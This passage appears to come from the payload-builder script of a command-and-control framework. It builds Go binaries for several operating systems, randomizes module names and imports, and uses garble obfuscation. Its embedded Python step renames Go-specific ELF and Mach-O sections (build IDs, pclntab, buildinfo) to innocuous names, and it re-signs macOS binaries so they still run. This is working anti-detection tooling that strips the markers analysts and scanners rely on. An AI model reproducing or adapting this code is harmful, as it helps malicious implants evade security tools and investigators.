                    b'.note.go.buildid': b'.note.bid',
                    b'.note.gnu.build-id': b'.note.gid',
                }

                for i in range(e_shnum):
                    sh = e_shoff + i * e_shentsize
                    sh_name_off = struct.unpack_from('<I', data, sh)[0]
                    name_abs = shstr_off + sh_name_off
                    if name_abs >= len(data):
                        continue
                    end = data.index(0, name_abs) if 0 in data[name_abs:name_abs+64] else name_abs+64
                    sec_name = bytes(data[name_abs:end])

                    if sec_name in renames:
                        new = renames[sec_name]
                        for j in range(len(sec_name)):
                            data[name_abs + j] = new[j] if j < len(new) else 0
                        modified = True

        # Darwin: rename Go-specific Mach-O section names
        if os_type == 'darwin':
            renames = [
                (b'__gopclntab',    b'__rodata1'),
                (b'__go_buildinfo', b'__bldmeta'),
                (b'__go_fipsinfo',  b'__certdata'),
                (b'__go_module',    b'__moddata'),
                (b'__typelink',     b'__tpdata'),
                (b'__itablink',     b'__itdata'),
            ]
            for old_name, new_name in renames:
                idx = data.find(old_name)
                while idx != -1:
                    for i in range(len(old_name)):
                        data[idx + i] = new_name[i] if i < len(new_name) else 0
                    modified = True
                    idx = data.find(old_name, idx + len(old_name))

        if modified:
            f.seek(0)
            f.write(data)
            f.truncate()

if __name__ == '__main__':
    main()
PYEOF
    python3 /tmp/postprocess.py "/output/${OUTPUT_FILENAME}" "${os}" && \
        echo "[+] Binary markers patched" || \
        echo "[!] Binary marker patching skipped"

    # Ad-hoc sign Darwin binaries (garble + postprocess invalidate Go's embedded signature;
    # macOS ARM64 kills binaries with invalid signatures)
    if [ "${os}" = "darwin" ]; then
        rcodesign sign "/output/${OUTPUT_FILENAME}" 2>&1 && \
            echo "[+] Darwin binary ad-hoc signed" || \
            echo "[!] Darwin ad-hoc signing failed (run 'codesign -f -s -' on target Mac)"
    fi
}

# Build handlers for each OS
build_linux() {
    echo "=== Building Linux binary ==="
    setup_build_dir "linux"
    local module_name=$(generate_random_module_name)
    initialize_go_mod "${module_name}"
    replace_imports "${module_name}"
    build_binary "linux" "${ARCH}" "${module_name}"
}

build_windows() {
    echo "=== Building Windows binary ==="
    setup_build_dir "windows"
    local module_name=$(generate_random_module_name)
    initialize_go_mod "${module_name}"
    replace_imports "${module_name}"
    build_binary "windows" "${ARCH}" "${module_name}"
}

build_darwin() {
    echo "=== Building Darwin binary ==="
    setup_build_dir "darwin"
    local module_name=$(generate_random_module_name)
    initialize_go_mod "${module_name}"
    replace_imports "${module_name}"
    build_binary "darwin" "${ARCH}" "${module_name}"
}

# Main execution
if [ "$BUILD" == "FALSE" ]; then
    echo "Build is set to FALSE, exiting."
    exit 1
fi

echo "=== Starting Build Process ==="
echo "Target OS: ${OS}"
echo "Target Architecture: ${ARCH}"
echo "Output Filename: ${OUTPUT_FILENAME}"
echo "=============================="

# Route to appropriate build function
case "${OS}" in
    "windows")
        build_windows
        ;;
    "linux")
        build_linux
        ;;
    "darwin")
        build_darwin
        ;;
    *)
        echo "Error: Unsupported OS specified: ${OS}"
        exit 1
        ;;
esac

# Copy build output to shared volume
if [ -f "/output/${OUTPUT_FILENAME}" ]; then
    echo "=== Build Complete ==="
    echo "Copying to shared volume..."
    cp "/output/${OUTPUT_FILENAME}" "/shared/${OUTPUT_FILENAME}"
    # Make file deletable by other containers (websocket runs as non-root user)
    chmod 666 "/shared/${OUTPUT_FILENAME}"
    chown 1001:1001 "/shared/${OUTPUT_FILENAME}" 2>/dev/null || true
    echo "Binary available at: /shared/${OUTPUT_FILENAME}"
    exit 0
else
    echo "Error: Build output file not found"
    exit 1
fi